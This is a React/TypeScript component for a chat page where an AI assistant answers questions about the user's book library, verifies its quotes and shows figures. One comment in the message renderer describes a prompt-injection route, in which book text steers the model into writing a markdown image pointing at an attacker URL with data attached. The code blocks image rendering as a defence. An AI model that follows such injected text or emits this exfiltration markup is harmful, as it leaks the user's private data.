import { Book02Icon, NoteEditIcon } from '@hugeicons/core-free-icons'
import { CheckCircle2, CircleAlert, CircleHelp, MessagesSquare } from 'lucide-react'
import { useEffect, useRef, useState, type ReactNode } from 'react'
import Markdown, { type Components } from 'react-markdown'
import { ChatSessions } from '@/components/ChatSessions'
import { FigureDialog, type FigureRef } from '@/components/FigureDialog'
import { ErrorNote } from '@/components/library'
import PromptBar, { type PromptBarCommand, type PromptBarSendDetail, type PromptBarSource } from '@/components/PromptBar'
import { Button } from '@/components/ui/button'
import { useAsync } from '@/hooks/use-async'
import { api, chat, figureUrl, pageImageUrl, type ChatMessage, type Media, type Verification } from '@/lib/api'
import { takePendingChat } from '@/lib/ask'
import { href } from '@/lib/route'
import { cn } from '@/lib/utils'

/** Slash commands shown in the prompt bar, expanded to plain requests before sending (omp has its own slash commands). */
const COMMANDS: (PromptBarCommand & { expand: string })[] = [
  { key: 'quiz', name: '/quiz', description: 'Questions on what you have read', expand: 'Quiz me on what I have read so far' },
  { key: 'passage', name: '/passage', description: 'Something worth reading now', expand: 'Give me one passage from my library worth reading right now, and why' },
  { key: 'journal', name: '/journal', description: 'Find pages for a journal entry', expand: 'Here is my journal entry. Refer me to pages, poems or chapters in my library that speak to it' },
  { key: 'explain', name: '/explain', description: 'Explain an idea from your books', expand: 'Explain, using my books' },
  { key: 'where', name: '/where', description: 'Where you are in every book', expand: 'Where am I in each book I have started? Suggest which to continue today' },
  { key: 'words', name: '/words', description: 'Rare words from your reading', expand: 'Find 5 uncommon words in the pages I have read, with the sentence and page for each' },
]

const TOOL_LABELS: Record<string, string> = {
  search: 'Searching your library',
  find_quote: 'Checking a quote',
  read_page: 'Reading a page',
  random_passage: 'Picking a passage',
  log_progress: 'Logging your page',
  resume: 'Checking where you are',
  list_books: 'Looking at your shelf',
  find_figures: 'Looking for figures',
  show_figure: 'Opening a figure',
  page_image: 'Opening the original page',
  my_notes: 'Reading your highlights',
  save_highlight: 'Saving a highlight',
  add_note: 'Saving a note',
}

function expand(text: string) {
  const m = text.match(/^\/(\w+)\s*([\s\S]*)$/)
  const command = m && COMMANDS.find((c) => c.key === m[1])
  return command ? `${command.expand}${m[2] ? `: ${m[2]}` : '.'}` : text
}

/** A quote the assistant gives is checked against the library once the reply is complete. */
function VerifiedQuote({ children, check }: { children?: ReactNode; check: boolean }) {
  const ref = useRef<HTMLQuoteElement>(null)
  const [result, setResult] = useState<Verification | null>(null)

  useEffect(() => {
    const text = ref.current?.textContent?.trim()
    if (!check || !text) return
    let live = true
    api.verify(text).then(
      (r) => live && setResult(r),
      () => undefined,
    )
    return () => {
      live = false
    }
  }, [check])

  const hit = result?.hits[0]
  return (
    <figure className="my-3">
      <blockquote ref={ref} className="border-l-2 border-primary/40 pl-4 font-serif italic">
        {children}
      </blockquote>
      {result ? (
        <figcaption
          className={cn(
            'mt-1 flex items-center gap-1 pl-4 text-xs',
            result.status === 'verified' ? 'text-emerald-400' : result.status === 'partial' ? 'text-amber-400' : 'text-destructive',
          )}
        >
          {result.status === 'verified' ? (
            <CheckCircle2 className="size-3.5" />
          ) : result.status === 'partial' ? (
            <CircleHelp className="size-3.5" />
          ) : (
            <CircleAlert className="size-3.5" />
          )}
          {result.status === 'verified' ? 'Verified word for word' : result.status === 'partial' ? 'Partly found' : 'Not found in your library'}
          {hit ? (
            <a href={href({ view: 'reader', bookId: hit.bookId, page: hit.page })} className="underline underline-offset-4">
              {hit.title}, p. {hit.page}
            </a>
          ) : null}
        </figcaption>
      ) : null}
    </figure>
  )
}

function MediaStrip({ media, onFigure }: { media: Media[]; onFigure: (f: FigureRef) => void }) {
  if (media.length === 0) return null
  return (
    <div className="mt-3 flex flex-wrap gap-3">
      {media.map((m) =>
        m.kind === 'figure' ? (
          <button
            key={`f${m.id}`}
            type="button"
            onClick={() => onFigure({ id: m.id })}
            className="overflow-hidden rounded-lg border border-border bg-white outline-none focus-visible:ring-2 focus-visible:ring-ring"
          >
            <img src={figureUrl(m.id)} alt={`Figure ${m.id}`} className="max-h-72 max-w-full object-contain" />
          </button>
        ) : (
          <a
            key={`p${m.bookId}-${m.page}`}
            href={href({ view: 'reader', bookId: m.bookId, page: m.page })}
            className="overflow-hidden rounded-lg border border-border bg-white"
          >
            <img src={pageImageUrl(m.bookId, m.page)} alt={`Page ${m.page}`} className="max-h-96 object-contain" />
          </a>
        ),
      )}
    </div>
  )
}

function Message({ m, final, onFigure }: { m: ChatMessage; final: boolean; onFigure: (f: FigureRef) => void }) {
  if (m.role === 'user') {
    return <div className="ml-auto max-w-[85%] rounded-2xl bg-muted px-4 py-2.5 whitespace-pre-wrap">{m.text}</div>
  }
  const components: Components = {
    blockquote: ({ children }) => <VerifiedQuote check={final}>{children}</VerifiedQuote>,
    a: ({ children, href: url }) => (
      <a href={url} target="_blank" rel="noreferrer" className="underline underline-offset-4">
        {children}
      </a>
    ),
    // Models can be steered by book text into `![](https://attacker/?data)`; the app shows figures itself.
    img: () => null,
  }
  return (
    <div className="max-w-none text-[0.95rem] leading-relaxed [&_h1,&_h2,&_h3]:mt-4 [&_h1,&_h2,&_h3]:font-semibold [&_li]:my-1 [&_ol]:list-decimal [&_ol]:pl-5 [&_p]:my-2 [&_strong]:font-semibold [&_ul]:list-disc [&_ul]:pl-5">
      <Markdown components={components}>{m.text}</Markdown>
      <MediaStrip media={m.media} onFigure={onFigure} />
    </div>
  )
}

export function Chat() {
  const [version, setVersion] = useState(0) // bump to reload the open conversation after switching chats
  const history = useAsync(api.chatHistory, `history-${version}`)
  const sessions = useAsync(api.chatSessions, 'sessions')
  const books = useAsync(api.books, 'books')
  const [messages, setMessages] = useState<ChatMessage[]>([])
  const [busy, setBusy] = useState(false)
  const [activity, setActivity] = useState<string | null>(null)
  const [error, setError] = useState<Error | null>(null)
  const [figure, setFigure] = useState<FigureRef | null>(null)
  const [showList, setShowList] = useState(false)
  const journals = useRef(new Map<string, string>())
  const bottom = useRef<HTMLDivElement>(null)
  const handedOver = useRef(false)

  const send = async (shown: string, prompt: string) => {
    setError(null)
    setBusy(true)
    setMessages((prev) => [...prev, { role: 'user', text: shown, media: [] }, { role: 'assistant', text: '', media: [] }])
    const patch = (fn: (m: ChatMessage) => ChatMessage) =>
      setMessages((prev) => [...prev.slice(0, -1), fn(prev[prev.length - 1] ?? { role: 'assistant', text: '', media: [] })])
    try {
      for await (const e of chat(prompt)) {
        if (e.t === 'text') {
          setActivity(null)
          patch((m) => ({ ...m, text: m.text + e.d }))
        } else if (e.t === 'break') {
          patch((m) => (m.text && !m.text.endsWith('\n\n') ? { ...m, text: `${m.text}\n\n` } : m))
        } else if (e.t === 'tool') {
          setActivity(TOOL_LABELS[e.name] ?? 'Working')
          const media = e.media
          if (media) patch((m) => ({ ...m, media: [...m.media, media] }))
        } else if (e.t === 'done' && e.status === 'error') {
          setError(new Error(e.error ?? 'The reply failed.'))
        }
      }
    } catch (e) {
      setError(e instanceof Error ? e : new Error(String(e)))
    } finally {
      setBusy(false)
      setActivity(null)
      sessions.reload() // a new chat gets its title from its first question
    }
  }

  // Show the open conversation whenever it loads; the first time, also send anything handed over from another view.
  useEffect(() => {
    if (!history.data) return
    setMessages(history.data)
    if (handedOver.current) return
    handedOver.current = true
    const pending = takePendingChat()
    if (pending) void send(pending, pending)
    // `send` is recreated every render; the effect only cares about history arriving.
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [history.data])

  useEffect(() => {
    bottom.current?.scrollIntoView({ block: 'end' })
  }, [messages.length, busy])

  const onSend = (text: string, detail: PromptBarSendDetail) => {
    const attached = detail.attachments.map((name) => `Journal entry "${name}":\n${journals.current.get(name) ?? ''}`)
    const prompt = [expand(text), ...attached].filter(Boolean).join('\n\n')
    const shown = [text, ...detail.attachments.map((n) => `📎 ${n}`)].filter(Boolean).join('\n')
    void send(shown, prompt)
  }

  const attachJournal = () =>
    new Promise<string | undefined>((resolve) => {
      const input = document.createElement('input')
      input.type = 'file'
      input.accept = '.txt,.md,text/plain,text/markdown'
      input.onchange = async () => {
        const file = input.files?.[0]
        if (!file) return resolve(undefined)
        journals.current.set(file.name, (await file.text()).slice(0, 15000))
        resolve(file.name)
      }
      input.click()
    })

  const sources: PromptBarSource[] = [
    { key: 'journal', name: 'Journal entry', description: 'Attach a .txt or .md file', icon: NoteEditIcon, attach: true },
    ...(books.data ?? []).map((b) => ({
      key: `book-${b.id}`,
      name: b.title,
      description: b.author ?? undefined,
      icon: Book02Icon,
    })),
  ]

  /** New, open or delete a chat, then reload the list and the open conversation. */
  const run = async (action: () => Promise<unknown>) => {
    setError(null)
    try {
      await action()
      setMessages([]) // unmount the old thread so its quote checks never attach to the next chat's quotes
    } catch (e) {
      setError(e instanceof Error ? e : new Error(String(e)))
    }
    setShowList(false)
    sessions.reload()
    setVersion((v) => v + 1)
  }

  return (
    <div className="grid gap-8 lg:grid-cols-[15rem_minmax(0,1fr)]">
      <aside
        className={cn(
          showList ? 'block' : 'hidden',
          'lg:sticky lg:top-8 lg:block lg:max-h-[calc(100dvh-10rem)] lg:self-start lg:overflow-y-auto',
        )}
      >
        <ChatSessions
          sessions={sessions.data?.sessions ?? []}
          current={sessions.data?.current ?? null}
          busy={busy}
          onNew={() => void run(api.chatNew)}
          onOpen={(id) => void run(() => api.openChat(id))}
          onDelete={(id) => void run(() => api.deleteChat(id))}
        />
      </aside>

      <div className="flex min-h-[calc(100dvh-10rem)] min-w-0 flex-col">
        <header className="mb-6 flex items-end justify-between gap-4">
          <div>
            <h1 className="text-3xl font-semibold">Talk with your books</h1>
            <p className="mt-1 text-muted-foreground">
              Type <kbd className="rounded border border-border px-1">@</kbd> for a book or a journal file,{' '}
              <kbd className="rounded border border-border px-1">/</kbd> for quizzes and prompts. Quotes are checked against your
              library.
            </p>
          </div>
          <Button variant="outline" className="lg:hidden" onClick={() => setShowList((s) => !s)} aria-expanded={showList}>
            <MessagesSquare /> Chats
          </Button>
        </header>

        <div className="flex-1 space-y-6">
          {history.error ? <ErrorNote error={history.error} /> : null}
          {messages.map((m, i) => (
            <Message
              // Messages have no ids; position is their identity in an append-only thread.
              // eslint-disable-next-line react/no-array-index-key
              key={i}
              m={m}
              final={!(busy && i === messages.length - 1)}
              onFigure={setFigure}
            />
          ))}
          {/* Announces tool activity only; a live region on the thread would read every streamed token aloud. */}
          <p role="status" className="animate-pulse text-sm text-muted-foreground empty:hidden">
            {activity ? `${activity}…` : ''}
          </p>
          {error ? <ErrorNote error={error} /> : null}
          <div ref={bottom} />
        </div>

        <div className="sticky bottom-24 mt-6 flex justify-center">
          <PromptBar
            placeholder="Ask about your books"
            sources={sources}
            commands={COMMANDS}
            models={[]}
            efforts={[]}
            busy={busy}
            onSend={onSend}
            onStop={() => void api.chatAbort()}
            onAttach={attachJournal}
            width={760}
            maxRows={8}
            background="#1f1b26"
            menuBackground="#2a2533"
            sparkColor="#c9a27a"
          />
        </div>
      </div>

      <FigureDialog figure={figure} onClose={() => setFigure(null)} />
    </div>
  )
}
